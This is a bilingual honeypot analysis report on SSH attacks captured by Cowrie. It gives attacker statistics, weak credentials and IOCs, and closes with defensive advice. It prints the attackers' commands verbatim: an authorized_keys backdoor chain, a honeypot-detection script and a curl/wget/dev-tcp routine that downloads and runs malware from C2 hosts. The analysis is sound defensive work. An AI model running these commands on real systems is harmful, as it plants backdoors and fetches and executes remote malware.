# SSH Honeypot Attack Analysis Report
# SSH蜜罐攻击分析报告

**Date / 日期**: 2026-02-02
**Honeypot / 蜜罐**: Cowrie SSH Honeypot
**Duration / 时长**: 24 hours

---

## Executive Summary / 概要

This report documents real-world SSH attacks captured by a Cowrie honeypot over a 24-hour period. The data reveals sophisticated attack patterns including botnet propagation, honeypot detection scripts, and malware deployment.

本报告记录了Cowrie蜜罐在24小时内捕获的真实SSH攻击。数据揭示了复杂的攻击模式，包括僵尸网络传播、蜜罐检测脚本和恶意软件部署。

---

## Statistics Overview / 统计概览

| Metric / 指标 | Value / 数值 |
|---------------|--------------|
| Successful Logins / 成功登录 | 903 |
| Unique Attacker IPs / 独立攻击IP | 130 |
| Commands Executed / 执行命令数 | 1,190 |
| Malware Downloads / 恶意软件下载 | 232 |
| TCP Proxy Abuse / TCP代理滥用 | 87 |

---

## Top Attacking IPs / 攻击IP排名

| Rank | IP Address | Login Count |
|------|------------|-------------|
| 1 | 134.199.199.124 | 98 |
| 2 | 45.148.10.121 | 34 |
| 3 | 34.140.65.171 | 27 |
| 4 | 197.211.55.20 | 24 |
| 5 | 178.62.205.174 | 23 |
| 6 | 66.154.124.165 | 18 |
| 7 | 41.86.34.139 | 18 |
| 8 | 27.79.0.102 | 18 |
| 9 | 2.57.121.25 | 18 |
| 10 | 45.151.91.78 | 16 |

---

## Common Weak Passwords / 常见弱密码

| Username | Password |
|----------|----------|
| root | admin |
| root | 123456 |
| root | root |
| ubuntu | ubuntu |
| admin | admin |
| user | q1w2e3 |
| deploy | 123123 |
| nginx | 2026 |
| frappeuser | frappeuser |


---

## Attack Type 1: mdrfckr Botnet / mdrfckr僵尸网络

**Frequency / 频率**: 270 attacks
**Purpose / 目的**: SSH backdoor persistence / SSH后门持久化

### Attack Chain / 攻击链

```bash
# Step 1: Remove file protection / 移除文件保护
cd ~; chattr -ia .ssh; lockr -ia .ssh

# Step 2: Plant SSH backdoor / 植入SSH后门
cd ~ && rm -rf .ssh && mkdir .ssh && \
echo "ssh-rsa AAAAB3NzaC1yc2EAAABJQAAAQEA...mdrfckr">>.ssh/authorized_keys && \
chmod -R go= ~/.ssh && cd ~
```

### Analysis / 分析

The attacker plants their SSH public key into the victim's `authorized_keys` file, enabling password-less access. The key comment "mdrfckr" identifies this as part of a known cryptomining botnet.

攻击者将SSH公钥植入受害者的`authorized_keys`文件，实现免密登录。密钥注释"mdrfckr"表明这是已知加密货币挖矿僵尸网络的一部分。


---

## Attack Type 2: Honeypot Detection Script / 蜜罐检测脚本

**Frequency / 频率**: 64 attacks
**Purpose / 目的**: Identify honeypots before deploying malware / 在部署恶意软件前识别蜜罐

### Detection Script / 检测脚本

```bash
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:$PATH
uname=$(uname -s -v -n -m 2>/dev/null)
arch=$(uname -m 2>/dev/null)
uptime=$(cat /proc/uptime 2>/dev/null | cut -d. -f1)
cpus=$( (nproc || grep -c "^processor" /proc/cpuinfo) 2>/dev/null | head -1)
cpu_model=$( (grep -m1 -E "model name|Hardware" /proc/cpuinfo | cut -d: -f2-) )
cat_help=$( (cat --help 2>&1 | tr '\n' ' ') || cat --help 2>&1)
ls_help=$( (ls --help 2>&1 | tr '\n' ' ') || ls --help 2>&1)
last_output=$(last 2>/dev/null | head -n 10)
```

### Detection Points / 检测点

| Check | Real System | Honeypot |
|-------|-------------|----------|
| `ls --help` | Full help text | Error or short output |
| `cat /proc/uptime` | Uptime in seconds | Missing or fake |
| `nproc` | CPU count | Command not found |
| `cat /bin/echo` | ELF binary | Text or error |


---

## Attack Type 3: Malware Deployment / 恶意软件部署

**C2 Servers / C2服务器**: 
- `122.226.139.30:60127`
- `8.152.205.81:60112`

### Triple Download Mechanism / 三重下载机制

```bash
# Method 1: curl
curl http://C2_SERVER/linux -o /tmp/malware

# Method 2: wget (fallback)
if [ ! -f /tmp/malware ]; then 
    wget http://C2_SERVER/linux -O /tmp/malware
fi

# Method 3: Bash TCP (last resort)
if [ ! -f /tmp/malware ]; then 
    exec 6<>/dev/tcp/C2_IP/PORT
    echo -n 'GET /linux' >&6
    cat 0<&6 > /tmp/malware
fi

chmod +x /tmp/malware && /tmp/malware [BASE64_CONFIG]
```

### Malware Sample / 恶意软件样本

- **SHA256**: `a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2`
- **Packer**: UPX
- **Downloaded by**: 77 unique IPs


---

## Attack Type 4: TCP Proxy Abuse / TCP代理滥用

**Frequency / 频率**: 87 attempts

### Observed Targets / 观察到的目标

| Source IP | Target | Purpose |
|-----------|--------|---------|
| 45.148.10.121 | 1.1.1.1:80 | Connectivity test |
| 2.57.121.25 | 81.19.77.166:587 | SMTP spam relay |
| 27.79.0.102 | ip-who.com:80 | IP lookup |

Attackers abuse SSH port forwarding to relay traffic through compromised hosts.

攻击者滥用SSH端口转发，通过被入侵主机中继流量。


---

## Attack Type 5: Container Detection / 容器检测

```bash
cat /proc/1/mounts && ls /proc/1/; curl2; ps aux; ps
```

Attackers check if the system is running in a container (Docker/LXC) before proceeding.

攻击者在继续之前检查系统是否在容器中运行。

---

## IOCs (Indicators of Compromise) / 威胁指标

### SSH Public Key / SSH公钥
```
ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr
```

### C2 Servers / C2服务器
- `122.226.139.30:60127`
- `8.152.205.81:60112`

### Malware Hash / 恶意软件哈希
- `a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2`


---

## Recommendations / 建议

1. **Disable password authentication** / 禁用密码认证
2. **Use key-based authentication only** / 仅使用密钥认证
3. **Implement fail2ban** / 部署fail2ban
4. **Monitor authorized_keys changes** / 监控authorized_keys变更
5. **Block known C2 IPs** / 封锁已知C2 IP

---

## License / 许可

This research is released for educational and defensive purposes.

本研究仅用于教育和防御目的。

**Generated by Cowrie Honeypot Analysis**
